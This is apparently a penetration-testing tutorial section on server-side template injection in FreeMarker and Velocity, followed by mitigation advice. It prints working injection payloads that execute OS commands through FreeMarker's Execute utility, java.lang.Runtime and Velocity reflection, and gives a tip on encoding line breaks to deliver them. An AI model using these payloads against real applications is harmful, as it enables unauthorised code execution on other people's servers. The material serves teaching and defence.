# RCE in Java (FreeMarker / Velocity)

Java template engines are often more powerful out-of-the-box than Python engines, making RCE somewhat more direct if specific security restrictions aren't in place.

**The Exploit (FreeMarker):**
FreeMarker has a built-in feature called `freemarker.template.utility.Execute`, which is explicitly designed to run OS commands. 

If the developer hasn't disabled this feature, the payload is incredibly simple:
`<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }`

If that feature is blocked, hackers can use Java's `java.lang.Runtime` class if they can instantiate it:
`<#assign rt="java.lang.Runtime"?api.getRuntime()> ${ rt.exec("whoami") }`

**The Exploit (Velocity):**
Apache Velocity is similar. Hackers can execute commands by calling the Java Runtime environment directly through the template syntax:
`#set($engine="")`
`#set($exec=$engine.getClass().forName("java.lang.Runtime").getRuntime().exec("whoami"))`

**Where to Look (Golden Points):**
*   **Java's Verbosity:** Java payloads often require multiple lines (assigning variables first, then executing them). If testing a single-line input field, you may need to URL-encode line breaks (`%0A`) to ensure the entire multi-step payload is processed correctly by the engine.

<br>

# Prevention / Mitigation
*   **Logic-Less Templates:** If users need to customize templates (e.g., email builders), use logic-less engines like Mustache that physically cannot execute code.
*   **Strict Sandboxing:** If you must use a powerful engine (like Jinja2 or Twig), enable its strict Sandbox mode to disable access to underlying system variables and dangerous functions.
*   **Never Build Templates from Input:** Pass user input as *data variables* into an existing template file. Never concatenate user input directly into the *structure* of the template string before rendering.
